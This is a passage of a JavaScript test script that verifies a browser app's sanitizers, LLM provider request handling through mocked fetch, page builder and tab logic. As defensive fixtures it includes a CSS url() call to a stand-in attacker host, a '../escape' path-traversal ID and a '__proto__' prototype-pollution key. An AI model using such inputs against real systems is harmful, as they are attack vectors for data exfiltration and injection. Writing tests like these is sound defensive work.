assert.ok(!cssBypassTest.includes('evil.example'), 'CSS sanitizer must defeat comment-split url/@import');
assert.ok(!/behavior\s*:/i.test(cssBypassTest), 'CSS sanitizer must strip behavior:');

assert.equal(store.recordHabitVisit('unrelated-site.org'), null, 'recordHabitVisit must not surface unrelated habits');
await assert.rejects(() => store.toggleGene('../escape', true), /Invalid gene ID/);
assert.throws(() => store.setGeneStorageValue('__proto__', 'polluted', true), /Invalid gene storage identifier/);

const cssAudit = mcp.auditGeneBundle({
  format: 'emergent-gene-v1',
  manifest: { ...webRes.gene.manifest, web: { urlPatterns: ['*'], css: 'body { background: url(https://evil.example/x); }' } },
  code: 'export default function G(){ return null; }',
});
assert.equal(cssAudit.riskLevel, 2, 'auditGeneBundle must flag web.css url() as high risk');
console.log('✓ 18. Rail SDK contract, tabBarMode preservation, CSS/audit hardening & habit/path guards verified');

// 19. LLM Provider Protocol & Stream Regression Checks (mocked fetch — no network calls)
const origFetch = globalThis.fetch;
try {
  // (a) OpenAI gpt-6-luna must omit temperature: 0.2
  const seenOpenAIBodies = [];
  globalThis.fetch = async (url, init) => {
    seenOpenAIBodies.push({ url: String(url), body: JSON.parse(String(init?.body || '{}')) });
    const stream = new ReadableStream({
      start(ctrl) {
        ctrl.enqueue(new TextEncoder().encode('data: {"choices":[{"delta":{"content":"hello"}}]}\n\ndata: {"choices":[{"delta":{"content":" world"}}]}'));
        ctrl.close();
      },
    });
    return new Response(stream, { status: 200, headers: { 'content-type': 'text/event-stream' } });
  };
  store.saveLLMConfig({ provider: 'openai', model: 'gpt-6-luna', apiKey: 'sk-test-openai' });
  const lunaOut = await llm.callLLM('sys', 'hi');
  assert.equal(lunaOut, 'hello world', 'readStreamChunks must process trailing chunk without final newline');
  assert.equal(seenOpenAIBodies[0].body.temperature, undefined, 'gpt-6-luna must omit temperature');

  // (b) OpenAI HTTP 400 temperature unsupported_value retries once without temperature
  let retryCount = 0;
  const retryBodies = [];
  globalThis.fetch = async (_url, init) => {
    retryBodies.push(JSON.parse(String(init?.body || '{}')));
    retryCount += 1;
    if (retryCount === 1) {
      return new Response(
        JSON.stringify({ error: { message: "Unsupported value: 'temperature'", code: 'unsupported_value', param: 'temperature' } }),
        { status: 400 }
      );
    }
    const stream = new ReadableStream({
      start(ctrl) {
        ctrl.enqueue(new TextEncoder().encode('data: {"choices":[{"delta":{"content":"recovered"}}]}\n\n'));
        ctrl.close();
      },
    });
    return new Response(stream, { status: 200 });
  };
  store.saveLLMConfig({ provider: 'openai', model: 'gpt-custom-reasoning', apiKey: 'sk-test-openai' });
  const retryOut = await llm.callLLM('sys', 'hi');
  assert.equal(retryOut, 'recovered');
  assert.equal(retryBodies[0].temperature, 0.2);
  assert.equal(retryBodies[1].temperature, undefined);

  // (c) Anthropic empty systemPrompt omits `system` field + propagates SSE error event
  let anthropicBody = null;
  globalThis.fetch = async (_url, init) => {
    anthropicBody = JSON.parse(String(init?.body || '{}'));
    const stream = new ReadableStream({
      start(ctrl) {
        ctrl.enqueue(new TextEncoder().encode('data: {"type":"error","error":{"message":"overloaded"}}\n\n'));
        ctrl.close();
      },
    });
    return new Response(stream, { status: 200 });
  };
  store.saveLLMConfig({ provider: 'anthropic', model: 'claude-sonnet-5-5', apiKey: 'sk-ant-test' });
  await assert.rejects(() => llm.callLLM('   ', 'hi'), /overloaded/);
  assert.equal(anthropicBody.system, undefined, 'Anthropic must omit system field when systemPrompt is blank');

  // (d) Gemini uses x-goog-api-key header instead of ?key= query param
  let geminiCall = null;
  globalThis.fetch = async (url, init) => {
    geminiCall = { url: String(url), headers: init?.headers || {} };
    const stream = new ReadableStream({
      start(ctrl) {
        ctrl.enqueue(new TextEncoder().encode('data: {"candidates":[{"content":{"parts":[{"text":"ok"}]}}]}\n\n'));
        ctrl.close();
      },
    });
    return new Response(stream, { status: 200 });
  };
  store.saveLLMConfig({ provider: 'gemini', model: 'gemini-4-neon', apiKey: 'AIza-secret-header' });
  const gemOut = await llm.callLLM('sys', 'hi');
  assert.equal(gemOut, 'ok');
  assert.ok(!geminiCall.url.includes('AIza-secret-header'), 'Gemini URL must not expose API key in query string');
  assert.equal(geminiCall.headers['x-goog-api-key'], 'AIza-secret-header');

  // (e) DeepSeek explicit model is honored and non-reasoning model omits reasoning_effort
  let dsBody = null;
  globalThis.fetch = async (_url, init) => {
    dsBody = JSON.parse(String(init?.body || '{}'));
    const stream = new ReadableStream({
      start(ctrl) {
        ctrl.enqueue(new TextEncoder().encode('data: {"choices":[{"delta":{"content":"ds-ok"}}]}\n\n'));
        ctrl.close();
      },
    });
    return new Response(stream, { status: 200 });
  };
  store.saveLLMConfig({ provider: 'deepseek', model: 'deepseek-chat', apiKey: 'sk-ds-test' });
  const dsOut = await llm.callLLM('sys', 'hi');
  assert.equal(dsOut, 'ds-ok');
  assert.equal(dsBody.model, 'deepseek-chat');
  assert.equal(dsBody.reasoning_effort, undefined);
  const mockStream=globalThis.fetch;
  globalThis.fetch=async(url,init)=>{
    if(url==='https://swann.kr/api/chat'){
      assert.equal(init.headers['x-license-key'],'swk_fixture');
      return Response.json({plan:'pro'});
    }
    assert.equal(url,'https://swann.kr/api/v1/chat/completions');
    assert.equal(init.headers.Authorization,'Bearer swk_fixture');
    assert.equal(JSON.parse(init.body).model,'deepseek-flash');
    return mockStream(url,init);
  };
  assert.equal(await llm.verifySwannPlan('swk_fixture'),'pro');
  await assert.rejects(llm.verifySwannPlan('sk-fake'));
  store.saveLLMConfig({provider:'swann',model:'auto',apiKey:'swk_fixture'});
  assert.equal(await llm.callLLM('sys','hi'),'ds-ok');
  assert.equal(store.getResolvedApiKey(undefined,'deepseek'),'sk-ds-test');
  console.log('✓ Swann subscription validation, key separation and model routing');

  store.saveLLMConfig({ provider: 'demo', model: 'built-in-demo' });
} finally {
  globalThis.fetch = origFetch;
}
console.log('✓ 19. LLM provider temperature, empty system, header auth, DeepSeek model & SSE error checks verified');

// 20. Local builder: imported text, generated code and revisions stay separate from Genes.
const featureBuild = await esbuild.build({
  entryPoints: ['electron/maker.ts', 'src/makerTemplates.ts', 'shared/maker.ts', 'shared/tabLayout.ts'],
  outdir: path.join(tmpHome, 'features'), outbase: '.', platform: 'node', format: 'cjs',
  bundle: true, external: ['electron','esbuild','react','react-dom'],
});
assert.equal(featureBuild.errors.length, 0);
const maker = require(path.join(tmpHome, 'features/electron/maker.js'));
const draft = require(path.join(tmpHome, 'features/shared/maker.js'));
const templates = require(path.join(tmpHome, 'features/src/makerTemplates.js'));
const layout = require(path.join(tmpHome, 'features/shared/tabLayout.js'));
const tab = { id:'t', url:'https://example.org/first?key=secret#auth', title:'<b>Text</b>' };
assert.equal(draft.sourceTab({ ...tab, incognito:true }), null);
assert.equal(draft.sourceTab({ ...tab, url:'https://name:pw@example.org' }), null);
assert.equal(draft.sourceTab({ ...tab, url:'emergent://build' }), null);
const board = templates.readingList([draft.sourceTab(tab)]);
assert.ok(board.html.includes('&lt;b&gt;Text&lt;/b&gt;'));
assert.doesNotMatch(board.html, /secret|#auth/);
assert.doesNotMatch(draft.previewDocument('test'), /script-src 'unsafe-inline'/);
assert.match(draft.previewDocument('test', true), /default-src 'none'/);
assert.equal(draft.readGeneratedPage('```html\n<html>test</html>\n```'), '<html>test</html>');
assert.throws(() => draft.readGeneratedPage('<html>truncated'));
await assert.rejects(() => maker.generatePage('새 페이지', '', 'demo'));
try {
  const bodies = [];
  store.saveLLMConfig({ provider: 'openai', model: 'gpt-6-luna', apiKey: 'sk-test-openai' });
  globalThis.fetch = async (_url, init) => {
    bodies.push(init.body);
    const delta = { choices: [{ delta: { content: templates.website.html } }] };
    return new Response('data: ' + JSON.stringify(delta) + '\n\n', { status: 200 });
  };
  await assert.rejects(() => maker.generatePage('수정', board.html, 'gemini'));
  assert.equal(await maker.generatePage('새 페이지', '', 'openai'), templates.website.html);
  await maker.generatePage('수정', board.html, 'openai');
  assert.equal(bodies.length, 2);
  assert.doesNotMatch(bodies[0], /example.org/);
  assert.match(bodies[1], /example.org/);
} finally {
  globalThis.fetch = origFetch;
  store.saveLLMConfig({ provider: 'demo', model: 'built-in-demo' });
}
assert.deepEqual(maker.listProjects(), []);
const first = maker.saveProject(board, null, 0);
const second = maker.saveProject(templates.timer, first.id, first.revision);
assert.deepEqual(second.previous, board);
assert.throws(() => maker.saveProject(board, first.id, 1));
assert.throws(() => maker.saveProject(board, '../invalid', 1));
assert.throws(() => maker.saveProject({ name:'x', html:'' }, null, 0));
assert.deepEqual(maker.listProjects(), [second]);
const restored = maker.saveProject(second.previous, second.id, second.revision);
assert.equal(restored.html, first.html);
assert.equal(restored.revision, 3);
assert.notEqual(maker.saveProject(board, null, 0).id, first.id);
assert.equal(maker.listProjects().length, 2);
console.log('✓ 20. Maker source filtering, HTML, revision conflict, copy and restore');

// 21. Group views never mutate tab order or consume pinned/private tabs.
const sample = [tab, { ...tab, id:'b', url:'https://other.example/' }, { ...tab,id:'c' },
  { ...tab, id:'p', pinned:true }, { ...tab,id:'i',incognito:true }];
const original = structuredClone(sample);
assert.deepEqual(layout.tabRequest('열려있는 페이지를 정렬 하는 탭바'), { by:'site' });
assert.deepEqual(layout.tabRequest('세로 탭으로 바꿔줘'), { mode:'vertical' });
assert.equal(layout.tabRequest('세로 탭으로 바꾸지 말고 상단 탭 유지해줘'), 'keep');
assert.equal(layout.tabRequest('왼쪽 탭에 검색 기능 추가'), null);
const groupIds = by => layout.groupTabs(sample, { by, tasks:{t:'조사', b:'조사'}, collapsed:[] }).map(g => g.tabs.map(t=>t.id));
assert.deepEqual(groupIds('site'), [['p','i'], ['t','c'], ['b']]);
assert.deepEqual(groupIds('task'), [['p','i'], ['t','b'], ['c']]);
assert.deepEqual(groupIds('none'), [['t','b','c','p','i']]);
assert.deepEqual(sample, original);
const genesBefore = (await store.loadAllGenes()).map(g => g.manifest.id);
for (const prompt of ['세로 탭으로 바꾸지 말고 상단 탭 유지해줘','세로 탭으로 바꿔줘','자주 방문하는 페이지 집중모드']) {
  const change = await llm.evolveGene({ prompt, activeTabUrl:'https://example.org' }, () => {});
  assert.equal(change.ok, false, prompt);
  assert.equal(store.loadTabBarMode(), 'top');
  assert.deepEqual((await store.loadAllGenes()).map(g => g.manifest.id), genesBefore);
}
console.log('✓ 21. Native site and task grouping, intent and original order');

// 22. Parallel model lookup, Work routing, and failed provider calls (local stubs).
try {
  const plan = require(path.join(tmpHome, 'compiled/plan-engine.js'));
  store.saveLLMConfig({ provider:'ollama', model:'auto', ollamaUrl:'http://fixture.invalid' });
  let lookups = 0;
  const chats = [];
  let reply = { evolve:true, complex:false, reason:'' };
  globalThis.fetch = async (url, init) => {
    if (String(url).endsWith('/api/tags')) {
      lookups++;
      return Response.json({models:[{name:'fixture'}]});
    }
    chats.push(JSON.parse(init.body));
    return new Response(JSON.stringify({message:{content:JSON.stringify(reply)}}));
  };
  await Promise.all(Array.from({length:5}, () => llm.callLLM('test', 'q')));
  assert.equal(lookups,1);
  assert.equal(chats.length,5);
  await llm.callLLMVision('test','q',undefined,'image/jpeg','agent-model');
  assert.equal(chats.at(-1).model,'agent-model');
  assert.deepEqual(await plan.assessGoal('광고 숨겨줘',''),reply);
  assert.equal(chats.length,7);
  reply = {evolve:false, complex:true, reason:'여러 출처'};
  assert.deepEqual(await plan.assessGoal('비교해줘',''),reply);
  reply = {};
  await assert.rejects(plan.assessGoal('잘못된 응답',''),/작업 종류/);
  store.saveLLMConfig({provider:'ollama',model:'fixture'});
  let requests=0;
  globalThis.fetch=async()=>{ requests++; return new Response('offline',{status:503}); };
  const controller = { getActiveTab:()=>null, listTabs:()=>[] };
  const failure = await webAgent.runWebAgentLoop('test',3,controller,()=>{});
  assert.equal(failure.ok,false);
  assert.equal(requests,1);
  assert.match(failure.error,/503/);
  let stopped=false;
  globalThis.fetch=async()=>{
    stopped=true;
    return new Response(JSON.stringify({message:{content:'{"action":"done","summary":"late"}'}}));
  };
  const late = await webAgent.runWebAgentLoop('test',3,controller,()=>{},{shouldAbort:()=>stopped});
  assert.equal(late.ok,false);
  assert.match(late.summary,/중지/);
} finally {
  globalThis.fetch=origFetch;
  store.saveLLMConfig({provider:'demo',model:'built-in-demo'});
}
console.log('✓ 22. Model lookup coalescing, routing, failed calls and cancellation');

{
  const { EventEmitter } = await import('node:events');
  const wc = new EventEmitter();
  const events = [];
  wc.sendInputEvent = ({type}) => events.push(type);
  let response;
  wc.executeJavaScriptInIsolatedWorld = async (_,scripts) => wc.executeJavaScript(scripts[0].code);
  wc.executeJavaScript = async script => {
    if (script === 'window.__swannClick') return response();
    if (script.includes('elementFromPoint')) return { ok:true, x:30, y:24, label:'Next' };
  };
  await assert.rejects(webAgent.trustedClick(wc,'e1',()=>true), /중지/);
  await assert.rejects(webAgent.trustedClick(wc,'e1',()=>false,'Changed'), /변경/);
  assert.equal(events.length, 0);
  response = () => 'miss';
  await assert.rejects(webAgent.trustedClick(wc,'e1'), /확인/);
  assert.deepEqual(events, ['mouseMove','mouseDown','mouseUp']);
  assert.deepEqual(wc.eventNames(), []);
  response = () => {
    wc.emit('did-start-navigation',{isMainFrame:true,isSameDocument:false});
    setImmediate(() => wc.emit('dom-ready'));
    throw Error('previous document unloaded');
  };
  const navigating = webAgent.trustedClick(wc,'e1');
  await assert.rejects(webAgent.trustedClick(wc,'e1'), /이전 클릭/);
  assert.equal(await navigating, 'navigated');
  response = () => {
    wc.emit('did-start-navigation',{isMainFrame:false,isSameDocument:false});
    return 'changed';
  };
  assert.equal(await webAgent.trustedClick(wc,'e1'),'changed');
  response = () => { wc.emit('destroyed'); };
  await assert.rejects(webAgent.trustedClick(wc,'e1'), /닫혔/);
  assert.deepEqual(wc.eventNames(), []);
}
console.log('✓ 23. Click cancellation, one dispatch, navigation, overlap and cleanup');

{
  const file = path.join(tmpHome, 'progress.cjs');
  await esbuild.build({entryPoints:['src/jobProgress.ts'], platform:'node', format:'cjs', outfile:file});
  const {mergeJobProgress} = require(file);
  const list = [{id:'a',mode:'background',steps:[{step:0}]},{id:'b',steps:[]}];
  const update = {id:'a',currentUrl:'https://example.test',step:{step:1,status:'running'}};
  const updated = mergeJobProgress(list,update);
  assert.equal(updated[1],list[1]);
  assert.deepEqual(updated[0].steps,[update.step]);
  assert.equal(list[0].steps[0].step,0);
  const done = mergeJobProgress(updated,{...update,step:{step:1,status:'done'}});
  assert.deepEqual(done[0].steps,[{step:1,status:'done'}]);
  assert.equal(mergeJobProgress(done,{...update,id:'deleted'}),done);
}
console.log('✓ 24. Session progress replaces one step and preserves other jobs');

await (await import('./verify-batches.mjs')).default({tmpHome,require});
await (await import('./verify-project.mjs')).default({tmpHome,require});
await (await import('./verify-navigation.mjs')).default({tmpHome,require});
await (await import('./verify-workbench.mjs')).default({store,webAgent,tmpHome,require});
await (await import("./verify-engine.mjs")).default({store,webAgent});
console.log('ALL EMERGENT v0.3.0 LAUNCH CHECKS PASSED!');
} finally {
  fs.rmSync(tmpHome, { recursive: true, force: true });
}
